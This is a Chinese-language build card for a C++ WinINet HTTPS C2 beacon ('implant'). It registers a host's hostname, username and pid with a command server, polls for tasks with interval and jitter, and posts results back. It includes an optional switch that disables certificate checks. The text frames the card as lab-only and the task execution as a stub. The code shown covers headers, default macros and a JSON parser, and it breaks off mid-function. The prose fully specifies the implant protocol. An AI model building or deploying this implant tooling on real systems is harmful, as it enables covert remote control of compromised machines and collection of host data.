# HTTPS beacon 与会话封装（WinINet）
语言/运行时：C++17（MSVC 19.3x x64） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`wininet.lib`（WinINet）、`crypt32.lib`（服务器证书链与 SHA-256 查询）、MSVC 19.3x（`cl`） ｜ 前提与权限：仅已授权隔离靶场；普通用户权限（无需管理员）；出站 TCP 到 `<C2_HOST>:<C2_PORT>` 可达；持有 16–256 字符的 `<AUTH_TOKEN>` ｜ 动作：用 WinINet 建立 HTTPS 会话，按 D03/D04 发送 `/register` 注册 JSON、`/poll` beacon 信封、`/result` result 信封，经 `HttpQueryInfo`、`InternetQueryDataAvailable`、`InternetReadFile` 读取完整响应并映射退出码 ｜ 占位符：`<C2_HOST>`、`<C2_PORT>`、`<URI>`、`<USER_AGENT>`、`<AUTH_TOKEN>`、`<BEACON_INTERVAL>`、`<JITTER>`、`<MAX_FRAME>`、`<INSECURE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

本卡给出一个可编译的 C++17 单文件 `beacon_wininet.cpp`，用 WinINet 在隔离靶场完成 HTTPS 会话封装、注册、轮询与结果回传。帧格式、信封字段与错误短码按 [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）；`/register`、`/poll`、`/result` 的请求响应与状态码按 [server/API契约.md](../server/API契约.md)（R-C2X-D04）；占位符、配置优先级、日志字段与退出码按 [公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）。目录与相邻卡见 [代码卡 README](../README.md) 与 [控制通道与远程任务 README](../../README.md)。

## 证书校验：默认行为与隔离靶场条件

- 默认行为：不设置任何忽略标志时，WinINet 经 Schannel 对服务器证书做链信任（Windows 信任存储）、主机名匹配与有效期检查；撤销检查受系统/IE 设置影响。链不受信任、主机名不符、过期、吊销失败等会让 `HttpSendRequest` 失败，`GetLastError()` 返回 WinINet 错误码，例如 `ERROR_INTERNET_INVALID_CA`（12045）、`ERROR_INTERNET_SEC_CERT_CN_INVALID`（12038）、`ERROR_INTERNET_SEC_CERT_DATE_INVALID`（12037）、`ERROR_INTERNET_SEC_CERT_REV_FAILED`（12057）、`ERROR_INTERNET_SEC_CERT_REVOKED`（12170）。本卡把它们归为 `E_VERIFY`，退出码 3。请求标志含 `INTERNET_FLAG_NO_UI`，失败不会弹出交互式证书对话框。
- HTTPS 会话：`InternetConnectA(..., INTERNET_SERVICE_HTTP, INTERNET_FLAG_SECURE, 0)` 为该主机/端口建立 HTTPS 会话，`HttpOpenRequestA` 同时带 `INTERNET_FLAG_SECURE`；WinINet 文档说明 `INTERNET_FLAG_SECURE` 在 `HttpOpenRequest`/`InternetConnect` 中表示 SSL/PCT 安全语义，`InternetConnect` 上设置后其下请求继承安全标志；实际 TCP/TLS 连接在 `HttpSendRequest` 时建立。
- 推荐的靶场做法：用自签测试 CA 签发含 `<C2_HOST>` SAN 的服务端证书，把测试根 CA 导入当前用户信任存储（见 R-C2X-57 卡），客户端保持默认严格校验。`<C2_HOST>` 为 IP 字面量时，证书 SAN 必须包含该 IP，否则严格模式报主机名不匹配。
- 关闭校验仅限隔离靶场显式开关：`<INSECURE>=true`（环境变量 `CSKF_INSECURE=true`、JSON `insecure: true` 或 `--insecure`）时，本卡在 `HttpOpenRequest` 之后、`HttpSendRequest` 之前用 `InternetSetOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, ...)` 把 `SECURITY_FLAG_IGNORE_CERT_CN_INVALID`、`SECURITY_FLAG_IGNORE_CERT_DATE_INVALID`、`SECURITY_FLAG_IGNORE_UNKNOWN_CA`、`SECURITY_FLAG_IGNORE_REVOCATION`、`SECURITY_FLAG_IGNORE_WRONG_USAGE` 合并到现有标志；`InternetQueryOptionA` 先读已有值，读失败时从 0 起步。选择选项标志而非只在 `HttpOpenRequest` 传 `INTERNET_FLAG_IGNORE_CERT_CN_INVALID`/`INTERNET_FLAG_IGNORE_CERT_DATE_INVALID`，是因为后者只覆盖主机名与日期两类错误，不能覆盖自签证书的未知 CA 与吊销错误。风险：这些标志让中间人证书也能通过校验，使 TLS 失去身份认证能力；不得写入生产模板或默认值，启动时记 `tls.insecure` WARN。文档说明安全标志反映已发生事务的安全级别，发送后无法再改，因此必须在 `HttpSendRequest` 前设置。
- `--insecure` 不会改变网络上的握手内容：ClientHello、SNI、证书与 TLS 版本仍可在网络侧观测；它只关闭客户端本地校验。需要验证“默认校验失败”时，用同一自签证书先跑严格模式，应看到 `E_VERIFY` 与 12045/12038/12037 等错误码；加 `--insecure` 后才进入注册流程。

## 会话、代理、重定向、缓存与超时

- 调用链固定为 `InternetOpenA → InternetConnectA(INTERNET_SERVICE_HTTP, INTERNET_FLAG_SECURE) → HttpOpenRequestA → HttpSendRequestA → HttpQueryInfoA(HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER) → InternetQueryDataAvailable → InternetReadFile → InternetCloseHandle`。`HttpOpenRequestA` 以 `"POST"`、`"HTTP/1.1"` 创建请求；`HttpSendRequestA` 发送请求头与可选 JSON 体（文档：`lpOptional` 用于 POST/PUT 的附加数据），并读取响应头；状态码用 `HttpQueryInfoA` 的数字模式取回。
- 代理：`InternetOpenA(..., INTERNET_OPEN_TYPE_PRECONFIG, ...)` 沿用 WinINet/IE 的代理与 PAC 配置。文档说明默认对 `localhost`、`loopback`、`127.0.0.1`、`[::1]` 绕过代理；回环靶场默认值 `127.0.0.1` 不会经代理，而在隔离网段访问私网 IP 时可能被系统代理接管。需要强制直连时把该参数改为 `INTERNET_OPEN_TYPE_DIRECT`（本卡只在注释标出，不另设占位符）。不处理 407 代理认证：`NO_UI` 禁止弹窗，407 无 error 信封时按 `E_NET` 兜底。
- 重定向：`HttpOpenRequestA` 带 `INTERNET_FLAG_NO_AUTO_REDIRECT`，不自动跟随 3xx；收到 3xx 或重定向类 WinINet 错误时按 `E_NET`（2）退出，避免把 `Authorization: Bearer` 带到其他主机。若需人工确认跳转目标，先在抓包/代理日志确认后再改代码，不在本卡打开自动重定向。
- 缓存与 Cookie：请求标志含 `INTERNET_FLAG_RELOAD`、`INTERNET_FLAG_NO_CACHE_WRITE`、`INTERNET_FLAG_PRAGMA_NOCACHE`，强制向源站取响应且不写缓存，避免缓存的旧 200/204 被当成新任务或新回执；`INTERNET_FLAG_NO_COOKIES` 不读写共享 Cookie 库；`INTERNET_FLAG_NO_UI` 禁止 Cookie/证书交互界面。
- 响应读取：`HttpSendRequestA` 成功后，若状态不是 204，循环调用 `InternetQueryDataAvailable` 取可用字节数，再按可用字节数调用 `InternetReadFile`；读到 0 字节或可用字节数为 0 即结束。文档要求持续调用 `InternetReadFile` 直到成功且读取 0 字节；`InternetQueryDataAvailable` 声明的可读数量在读完前不会重算，本卡每轮按声明值读完再查询。HTTP/1.1 的 `Transfer-Encoding: chunked` 由 WinINet 解块，应用层拿到的已是响应体字节，分块边界不当作信封分片边界。204 不读取响应体。
- 上限与超时：请求体与响应体字节数均不得超过 `<MAX_FRAME>`（默认 1048576，D02 范围 1024–4194304）；超限按 `E_FRAME` 退出 3，不先分配无界内存。超时设在根句柄：`INTERNET_OPTION_CONNECT_TIMEOUT=10000`、`INTERNET_OPTION_SEND_TIMEOUT=10000`、`INTERNET_OPTION_RECEIVE_TIMEOUT=15000`（毫秒），`INTERNET_OPTION_CONNECT_RETRIES=2`。官方文档注明 `RECEIVE_TIMEOUT` 不是精细超时，触发可能比设定值晚至多 6 秒；多宿主主机的连接超时对全部地址累计。超时错误 `ERROR_INTERNET_TIMEOUT`（12002）映射 `E_TIMEOUT`，退出码 2。
- 句柄回收：请求句柄由局部 `HandleGuard` 在所有正常/异常路径调用 `InternetCloseHandle`；会话析构或重试前按“连接句柄→根句柄”的顺序关闭。全程同步调用，不使用回调或 `INTERNET_FLAG_ASYNC`。文档注明 WinINet 不支持服务端实现且不应在服务中使用；需要服务/服务端场景改用 WinHTTP（见 R-C2X-01）。

## 占位符与配置

程序按 D02 第 3 节优先级合并：命令行 > `CSKF_<NAME>` 环境变量 > JSON 字段（小写下划线）> 编译期宏 `<NAME>_DEFAULT`。`<AUTH_TOKEN>` 只允许来自 `CSKF_AUTH_TOKEN` 或未入库 JSON 的 `auth_token`；不设编译期默认宏，命令行 `--auth-token` 直接按 `E_ARG` 拒绝，避免令牌出现在进程列表。JSON 文件缺省路径 `./cskf.json`，显式路径（`--config` 或非空 `CSKF_CONFIG`）不存在或不可读退出 1；默认路径不存在时跳过文件层。未知 JSON 字段忽略，只在 WARN 级记一条不含量与键值的 `config.unknown`（`bytes` 为忽略字段数）。

| 占位符 | JSON 字段 | 环境变量 | 编译期宏 | 默认值 | 校验 |
| --- | --- | --- | --- | --- | --- |
| `<C2_HOST>` | `c2_host` | `CSKF_C2_HOST` | `CSKF_C2_HOST_DEFAULT` | `127.0.0.1` | 1–253 字符，仅 `[A-Za-z0-9.-]`，首尾不为 `-`/`.`；本卡按 WinINet 文档支持 IPv4 字面量与域名，IPv6 字面量未验证 |
| `<C2_PORT>` | `c2_port` | `CSKF_C2_PORT` | `CSKF_C2_PORT_DEFAULT` | `8443` | 整数 1–65535 |
| `<URI>` | `uri` | `CSKF_URI` | `CSKF_URI_DEFAULT` | `/api/v1` | 以 `/` 开头，1–256 字符，仅 `[A-Za-z0-9._~/-]`，不含 `//` 与尾部 `/` |
| `<USER_AGENT>` | `user_agent` | `CSKF_USER_AGENT` | `CSKF_USER_AGENT_DEFAULT` | `CSKF-LabBeacon/1.0 (Windows; WinINet)` | 1–256 个可打印 ASCII（0x20–0x7E），禁止 CR/LF；D02 固定表未列此项，本卡按同一映射规则扩展，公共表补列后以公共表为准 |
| `<AUTH_TOKEN>` | `auth_token` | `CSKF_AUTH_TOKEN` | 无（禁止编译期默认） | 无（必填） | 16–256 字符，仅 `[A-Za-z0-9._~-]`；空串视为未设置；缺失或非法退出 1 |
| `<BEACON_INTERVAL>` | `beacon_interval` | `CSKF_BEACON_INTERVAL` | `CSKF_BEACON_INTERVAL_DEFAULT` | `60` | 整数 1–86400 秒；注册响应返回的生效值会覆盖本地值 |
| `<JITTER>` | `jitter` | `CSKF_JITTER` | `CSKF_JITTER_DEFAULT` | `20` | 整数 0–90 百分比；注册响应返回的生效值会覆盖本地值 |
| `<MAX_FRAME>` | `max_frame` | `CSKF_MAX_FRAME` | `CSKF_MAX_FRAME_DEFAULT` | `1048576` | 整数 1024–4194304 字节；按 D02 越界退出 1，不采用 D03 的启动截断；注册响应返回值校验后覆盖本地值 |
| `<INSECURE>` | `insecure` | `CSKF_INSECURE` | `CSKF_INSECURE_DEFAULT` | `false`（宏值 0） | 布尔 `true`/`false`；仅隔离靶场显式开启，命令行 `--insecure`/`--secure` 可覆盖 |
| `<CONFIG_FILE>` | —（入口） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `./cskf.json` | CLI `--config` > 环境变量 > 默认；JSON ≤1 MiB、UTF-8 无 BOM、顶层对象、无重复键 |
| `<LOG_LEVEL>` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `INFO` | 枚举 `DEBUG`/`INFO`/`WARN`/`ERROR` |

类型与解析失败按 D02：JSON 语法错误、BOM、重复键、非 UTF-8、顶层非对象退出 3（`E_JSON`）；JSON 字段类型不符或环境变量数值/布尔解析失败退出 3（`E_VERIFY`）；命令行语法/缺值/未知参数、必填缺失、格式或范围不符退出 1（`E_ARG`）。`c2_host` 校验失败、URI 格式不符、UA 含控制字符、`max_frame` 小于 1024 或大于 4194304 均在合并后拒绝。

## 端点、信封与错误映射（与 D03/D04 对齐）

| 端点 | 请求体 | 成功响应处理 | 失败分支 |
| --- | --- | --- | --- |
| `POST <URI>/register` | D04 第 3 节独立 JSON 对象，不是信封：`v=1`、由主机名派生的稳定 `implant_id`、`hostname`、`username`、`os="windows"`、`arch`、`pid`、`interval`、`jitter` | 仅 `200` 独立注册 JSON：校验 `v=1`、`sid` 为 16 位小写十六进制、`interval`/`jitter`/`max_frame`/`lease_seconds` 范围与 `server_ts`；采用服务端生效参数 | 非 200 先按 `error` 信封 `err`/`rc` 分支，无合法信封按 HTTP 兜底；`401`→`E_AUTH`(4)，`400`→`E_ARG`(1)，`413`→`E_FRAME`(3)，`503`→`E_INTERNAL`(2) |
| `POST <URI>/poll` | D03 `beacon` 信封：`v=1`、`type="beacon"`、`sid`、`tid=""`、`seq=0`、`total=1`、`enc="json"`、`ts`、`data={"status":"idle","load":<0-100>,"last_rc":<0-4>}`（有已完成任务时附可选 `ack_tid`） | `204` 无响应体且无 `Content-Type`/`Content-Length`：记 `poll.empty`，正常休眠或 `--once` 退出 0；`200` 为单分片 `task` 信封：`v=1`、`type="task"`、`sid` 等于当前会话、`tid` 16 位小写十六进制、`seq=0`、`total=1`、`enc="json"`、`data.command` 1–128 字节、可选 `args` 字符串数组 ≤32 项且每项 ≤512 字节、可选 `timeout_s` 1–3600 | `200` 携带 `type="error"` 时按错误信封处理；未知 `v`/`type` 分别为 `E_VERSION`/`E_TYPE`(3)；`sid`/`tid`/`enc`/字段格式按 D03 为 `E_ARG`(1)；`seq`/`total` 非法或 `total>1` 为 `E_FRAG`(3)；响应 JSON 非法为 `E_JSON`(3) |
| `POST <URI>/result` | D03 单分片 `result` 信封：`v=1`、`type="result"`、`sid`、`tid`、`seq=0`、`total=1`、`enc="json"`、`ts`、`rc=0`、`err="E_OK"`、`data={"command":...,"args":[...],"transport":"wininet-stub","executed":false}` | 仅 `200` + `ack` 信封：`type="ack"`、`v=1`、`sid` 与 `tid` 回显匹配、`seq=0`、`total=1`、`enc="json"`、`data.received=true`、`data.task_state` 为 `completed` 或 `failed`；记 `result.ack` 并更新 `ack_tid`/`last_rc` | 单分片 `result` 收到 `202` 按 `E_VERIFY`(3) 拒绝（D04 的 `202` 只用于未收齐的多分片）；`409` 合法错误信封 `E_TIMEOUT` 为退出 2，`E_FRAG` 为退出 3；`401` 合法信封 `E_AUTH`/`E_PERM` 退出 4 |

HTTP 状态兜底（响应体无法解析为合法 `error` 信封时）：`400`→`E_ARG`(1)、`401`→`E_AUTH`(4)、`404`→`E_NOT_FOUND`(1)、`409`→`E_FRAG`(3)、`413`→`E_FRAME`(3)、`429`→`E_RATE_LIMIT`(2)、`503`→`E_INTERNAL`(2)、`200`→`E_VERIFY`(3，200 承载错误体但信封非法)、其他（含 3xx、407、未列 5xx）→`E_NET`(2)。`error` 信封校验 `v=1`、`type="error"`、`err` 为 D02 第 5.2 节已知非 `E_OK` 短码、`rc` 与该短码分类一致、`data` 为字符串；不一致视为无合法信封并走兜底。

本卡是传输与信封往返卡，不执行命令：收到 `task` 后回传的 `result.data` 明确写 `"transport":"wininet-stub","executed":false`，外层仍取 `rc=0`、`err="E_OK"` 以便验证 `/result`→`200 ack` 链路；组装真实任务执行时由 R-C2X-130 等执行模块替换 `data` 与 `rc`/`err`，否则服务端会把任务记为完成但命令并未执行。本卡也只实现 D04 v1 的单分片任务：`total>1` 的 `task` 按 `E_FRAG`(3) 拒绝，不分片上传 `result`。

## 日志与脱敏

- 日志为 JSON Lines，逐行写 `stderr`，字段按 D02 第 4 节：固定 `ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component="implant"`、`event`、`session_id`、`task_id`、`rc`、`msg`，可选 `err`、`remote_addr`、`bytes`、`duration_ms`。不启用日志文件，不写本地工作树或仓库的绝对路径、相对路径。
- 事件名：`config.loaded`、`config.unknown`、`tls.insecure`、`register.ok`、`beacon.sent`、`poll.empty`、`task.recv`、`result.sent`、`result.ack`、`tls.cert`（DEBUG，仅 `secure`/证书主题前 100 字节/证书 SHA-256 前 8 字节十六进制）、`sleep.start`（DEBUG）、`retry.backoff`、`shutdown`；失败时事件为调用阶段如 `register.send`、`register.resp`、`poll.resp`、`result.resp`、`tls.option`、`config.fail`、`run.fail`。
- 脱敏：不记录 `<AUTH_TOKEN>`、`Authorization` 请求头、请求/响应体全文（只记 `bytes` 长度与 `msg`）；发送后立即用 `SecureZeroMemory` 擦除请求头缓冲中的令牌副本。`msg`/`err` 经 UTF-8 清洗为单行并截断到 256 字节；`err` 形如 `E_VERIFY: wininet error 12045` 或 `E_AUTH: HTTP 401`。`--log-level` 过滤低于阈值的日志。

## 代码

以下 5 个代码单元是同一个 `beacon_wininet.cpp` 的连续分段，按顺序拼接即为完整单文件；每段前的说明对应其职责，代码块后紧跟 `条件：` 与 `检测/噪声：`。头文件只使用 Windows SDK 与 C++17 标准库，JSON 解析/转义、配置、日志、会话与协议辅助均随卡给出。

第 1 个单元是文件头、编译默认宏、JSON 值/解析器/序列化与转义清洗、错误对象及 JSON Lines 日志（D02 第 4 节，写 stderr）。
```cpp
// beacon_wininet.cpp — WinINet HTTPS beacon 与会话封装（仅已授权隔离靶场）
// 依赖：Windows 10/11 x64、Windows SDK 10.0.22621、wininet.lib、crypt32.lib
// 构建：cl /nologo /std:c++17 /EHsc /W4 /utf-8 /DUNICODE /D_UNICODE beacon_wininet.cpp /link wininet.lib crypt32.lib
// 配置优先级：命令行 > CSKF_* 环境变量 > cskf.json > 编译期默认宏（D02 公共约定）
// 输出：JSON Lines 日志写 stderr；退出码 0 成功、1 参数错误、2 网络/远端不可用、3 校验/解析失败、4 权限不足

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00 // Windows 10/11：启用 GetSystemTimePreciseAsFileTime 等 API
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#ifndef NOMINMAX
#define NOMINMAX // 避免 windows.h 的 min/max 宏与 std::min 冲突
#endif

#include <windows.h>
#include <wininet.h>
#include <wincrypt.h>

#include <algorithm>
#include <cerrno>
#include <chrono>
#include <cmath>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <fstream>
#include <random>
#include <set>
#include <string>
#include <thread>
#include <utility>
#include <vector>

#ifdef _MSC_VER
#pragma comment(lib, "wininet.lib") // WinINet API
#pragma comment(lib, "crypt32.lib") // 服务器证书链/摘要查询
#endif

// Windows SDK 10.0.22621 的 wininet.h 已定义此值；保留兜底宏以便旧头文件也能编译。
#ifndef INTERNET_OPTION_SERVER_CERT_CHAIN_CONTEXT
#define INTERNET_OPTION_SERVER_CERT_CHAIN_CONTEXT 105
#endif

// ---- 编译期默认宏（CSKF_<NAME>_DEFAULT）；只使用隔离靶场默认值，不含真实地址与凭据 ----
#ifndef CSKF_C2_HOST_DEFAULT
#define CSKF_C2_HOST_DEFAULT "127.0.0.1"
#endif
#ifndef CSKF_C2_PORT_DEFAULT
#define CSKF_C2_PORT_DEFAULT 8443
#endif
#ifndef CSKF_URI_DEFAULT
#define CSKF_URI_DEFAULT "/api/v1"
#endif
#ifndef CSKF_USER_AGENT_DEFAULT
#define CSKF_USER_AGENT_DEFAULT "CSKF-LabBeacon/1.0 (Windows; WinINet)"
#endif
#ifndef CSKF_BEACON_INTERVAL_DEFAULT
#define CSKF_BEACON_INTERVAL_DEFAULT 60
#endif
#ifndef CSKF_JITTER_DEFAULT
#define CSKF_JITTER_DEFAULT 20
#endif
#ifndef CSKF_MAX_FRAME_DEFAULT
#define CSKF_MAX_FRAME_DEFAULT 1048576
#endif
#ifndef CSKF_INSECURE_DEFAULT
#define CSKF_INSECURE_DEFAULT 0 // 仅隔离靶场；生产/默认构建保持 0（严格校验）
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
// <AUTH_TOKEN> 不设编译期默认宏：只允许从 CSKF_AUTH_TOKEN 环境变量或未入库 JSON 的 auth_token 读取。
```
条件：随同一单文件编译；本子块仅包含文件头、头文件引用与编译期默认宏，默认主机为回环 `127.0.0.1`、端口 `8443`，`<AUTH_TOKEN>` 不设编译期默认宏。
检测/噪声：本子块无运行期行为；只在编译阶段展开宏与包含 Windows SDK 头文件，不访问网络、文件或注册表。

续第 1 个单元：JSON 值类型、转义与 `JsonParser` 字符串解析（仍属同一单文件连续源码）。
```cpp

// ============================================================================
// 1. JSON 值、解析器与序列化辅助（不依赖卡内未给出的第三方头文件）
// ============================================================================

struct Json {
    enum class Type { Null, Bool, Number, String, Array, Object };
    Type type = Type::Null;
    bool b = false;
    bool is_int = false; // 数字是否按 JSON 整数（无 . 与 e/E）解析
    long long i = 0;
    double d = 0.0;
    std::string s;
    std::vector<Json> a;
    std::vector<std::pair<std::string, Json>> o;

    // 只在对象内查找键；重复键在解析阶段即被拒绝。
    const Json* find(const std::string& key) const {
        if (type != Type::Object) return nullptr;
        for (const auto& kv : o) {
            if (kv.first == key) return &kv.second;
        }
        return nullptr;
    }
};

struct JsonError {
    std::string what;
};

class JsonParser {
public:
    explicit JsonParser(const std::string& src) : s_(src) {}

    Json parse_document() {
        Json v = parse_value(0);
        ws();
        if (pos_ != s_.size()) fail("trailing characters after JSON value");
        return v;
    }

private:
    const std::string& s_;
    size_t pos_ = 0;

    [[noreturn]] void fail(const std::string& why) const {
        throw JsonError{why + " at byte " + std::to_string(pos_)};
    }
    void ws() {
        while (pos_ < s_.size()) {
            char c = s_[pos_];
            if (c == ' ' || c == '\t' || c == '\n' || c == '\r') ++pos_;
            else break;
        }
    }
    char peek() const {
        if (pos_ >= s_.size()) fail("unexpected end of JSON");
        return s_[pos_];
    }
    void expect_word(const char* w) {
        size_t n = std::strlen(w);
        if (s_.compare(pos_, n, w) != 0) fail("invalid literal");
        pos_ += n;
    }
    static void append_utf8(std::string& out, unsigned cp) {
        if (cp <= 0x7F) {
            out.push_back(static_cast<char>(cp));
        } else if (cp <= 0x7FF) {
            out.push_back(static_cast<char>(0xC0 | (cp >> 6)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else if (cp <= 0xFFFF) {
            out.push_back(static_cast<char>(0xE0 | (cp >> 12)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else {
            out.push_back(static_cast<char>(0xF0 | (cp >> 18)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 12) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        }
    }
    unsigned parse_hex4() {
        if (pos_ + 4 > s_.size()) fail("truncated \\u escape");
        unsigned v = 0;
        for (int k = 0; k < 4; ++k) {
            char c = s_[pos_++];
            v <<= 4;
            if (c >= '0' && c <= '9') v |= static_cast<unsigned>(c - '0');
            else if (c >= 'a' && c <= 'f') v |= static_cast<unsigned>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') v |= static_cast<unsigned>(c - 'A' + 10);
            else fail("invalid hex digit in \\u escape");
        }
        return v;
    }
    std::string parse_string() {
        if (peek() != '"') fail("expected string");
        ++pos_;
        std::string out;
        while (pos_ < s_.size()) {
            unsigned char c = static_cast<unsigned char>(s_[pos_++]);
            if (c == '"') return out;
            if (c < 0x20) fail("unescaped control character in string");
            if (c == '\\') {
                if (pos_ >= s_.size()) fail("truncated escape");
                char e = s_[pos_++];
                switch (e) {
                    case '"': out.push_back('"'); break;
                    case '\\': out.push_back('\\'); break;
                    case '/': out.push_back('/'); break;
                    case 'b': out.push_back('\b'); break;
                    case 'f': out.push_back('\f'); break;
                    case 'n': out.push_back('\n'); break;
                    case 'r': out.push_back('\r'); break;
                    case 't': out.push_back('\t'); break;
                    case 'u': {
                        unsigned cp = parse_hex4();
                        if (cp >= 0xD800 && cp <= 0xDBFF) {
                            if (pos_ + 2 > s_.size() || s_[pos_] != '\\' || s_[pos_ + 1] != 'u') {
                                fail("lone high surrogate");
                            }
                            pos_ += 2;
                            unsigned lo = parse_hex4();
                            if (lo < 0xDC00 || lo > 0xDFFF) fail("invalid low surrogate");
                            cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                        } else if (cp >= 0xDC00 && cp <= 0xDFFF) {
                            fail("lone low surrogate");
                        }
                        append_utf8(out, cp);
                        break;
                    }
                    default: fail("invalid escape");
                }
            } else if (c < 0x80) {
                out.push_back(static_cast<char>(c));
            } else {
                // 原始 UTF-8 多字节序列：这里直接校验，拒绝非法字节与过长编码。
                int n = 0;
                unsigned cp = 0;
                if ((c & 0xE0) == 0xC0) {
                    n = 1;
                    cp = c & 0x1F;
                    if (cp < 2) fail("overlong UTF-8");
                } else if ((c & 0xF0) == 0xE0) {
                    n = 2;
                    cp = c & 0x0F;
                } else if ((c & 0xF8) == 0xF0) {
                    n = 3;
                    cp = c & 0x07;
                    if (cp > 4) fail("UTF-8 codepoint out of range");
                } else {
                    fail("invalid UTF-8 lead byte");
                }
                if (pos_ + static_cast<size_t>(n) > s_.size()) fail("truncated UTF-8 sequence");
                out.push_back(static_cast<char>(c));
                for (int k = 0; k < n; ++k) {
                    unsigned char cc = static_cast<unsigned char>(s_[pos_++]);
                    if ((cc & 0xC0) != 0x80) fail("invalid UTF-8 continuation");
                    out.push_back(static_cast<char>(cc));
                    cp = (cp << 6) | (cc & 0x3F);
                }
                if ((n == 2 && cp < 0x800) || (n == 3 && cp < 0x10000) || cp > 0x10FFFF ||
                    (cp >= 0xD800 && cp <= 0xDFFF)) {
                    fail("invalid UTF-8 codepoint");
                }
            }
        }
        fail("unterminated string");
    }
```
条件：随同一单文件编译；`JsonParser` 的 `parse_string` 与 `\uXXXX` 转义解码只读取内存文本，遇到非法字符串或转义抛 `JsonError`。
检测/噪声：本子块无独立系统行为；纯内存字符解析，不产生文件、注册表、进程或网络事件。

续第 1 个单元：`JsonParser` 的数字、数组、对象与值解析，按嵌套深度上限 64 递归。
```cpp
    Json parse_number() {
        size_t start = pos_;
        if (s_[pos_] == '-') ++pos_;
        if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') fail("invalid number");
        if (s_[pos_] == '0') {
            ++pos_;
            if (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') fail("leading zero in number");
        } else {
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        }
        bool is_float = false;
        if (pos_ < s_.size() && s_[pos_] == '.') {
            is_float = true;
            ++pos_;
            if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') fail("missing fraction digits");
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        }
        if (pos_ < s_.size() && (s_[pos_] == 'e' || s_[pos_] == 'E')) {
            is_float = true;
            ++pos_;
            if (pos_ < s_.size() && (s_[pos_] == '+' || s_[pos_] == '-')) ++pos_;
            if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9') fail("missing exponent digits");
            while (pos_ < s_.size() && s_[pos_] >= '0' && s_[pos_] <= '9') ++pos_;
        }
        std::string num = s_.substr(start, pos_ - start);
        Json j;
        j.type = Json::Type::Number;
        errno = 0;
        if (!is_float) {
            char* end = nullptr;
            long long v = std::strtoll(num.c_str(), &end, 10);
            if (errno == ERANGE || end != num.c_str() + num.size()) fail("integer out of range");
            j.is_int = true;
            j.i = v;
            j.d = static_cast<double>(v);
        } else {
            char* end = nullptr;
            double v = std::strtod(num.c_str(), &end);
            if (end != num.c_str() + num.size() || !std::isfinite(v)) fail("invalid number value");
            j.is_int = false;
            j.d = v;
        }
        return j;
    }
    Json parse_array(int depth) {
        Json j;
        j.type = Json::Type::Array;
        ++pos_; // '['
        ws();
        if (peek() == ']') {
            ++pos_;
            return j;
        }
        for (;;) {
            j.a.push_back(parse_value(depth + 1));
            ws();
            char c = peek();
            if (c == ',') {
                ++pos_;
                continue;
            }
            if (c == ']') {
                ++pos_;
                return j;
            }
            fail("expected ',' or ']' in array");
        }
    }
    Json parse_object(int depth) {
        Json j;
        j.type = Json::Type::Object;
        ++pos_; // '{'
        ws();
        if (peek() == '}') {
            ++pos_;
            return j;
        }
        std::set<std::string> seen;
        for (;;) {
            ws();
            std::string key = parse_string();
            if (!seen.insert(key).second) fail("duplicate object key");
            ws();
            if (peek() != ':') fail("expected ':' after object key");
            ++pos_;
            Json val = parse_value(depth + 1);
            j.o.emplace_back(std::move(key), std::move(val));
            ws();
            char c = peek();
            if (c == ',') {
                ++pos_;
                continue;
            }
            if (c == '}') {
                ++pos_;
                return j;
            }
            fail("expected ',' or '}' in object");
        }
    }
    Json parse_value(int depth) {
        if (depth > 64) fail("JSON nesting too deep");
        ws();
        char c = peek();
        if (c == '{') return parse_object(depth);
        if (c == '[') return parse_array(depth);
        if (c == '"') {
            Json j;
            j.type = Json::Type::String;
            j.s = parse_string();
            return j;
        }
        if (c == 't') {
            expect_word("true");
            Json j;
            j.type = Json::Type::Bool;
            j.b = true;
            return j;
        }
        if (c == 'f') {
            expect_word("false");
            Json j;
            j.type = Json::Type::Bool;
            j.b = false;
            return j;
        }
        if (c == 'n') {
            expect_word("null");
            Json j;
            j.type = Json::Type::Null;
            return j;
        }
        if (c == '-' || (c >= '0' && c <= '9')) return parse_number();
        fail("unexpected token");
    }
};
```
条件：随同一单文件编译；`parse_number`/`parse_array`/`parse_object`/`parse_value` 只读取内存文本并按深度限制递归，不执行外部输入。
检测/噪声：无独立系统行为；纯内存解析，不产生文件、注册表、进程或网络事件。

续第 1 个单元：JSON 序列化与 UTF-8 清洗/截断辅助。
```cpp

static std::string json_escape(const std::string& in) {
    std::string out;
    out.reserve(in.size() + 8);
    for (unsigned char c : in) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
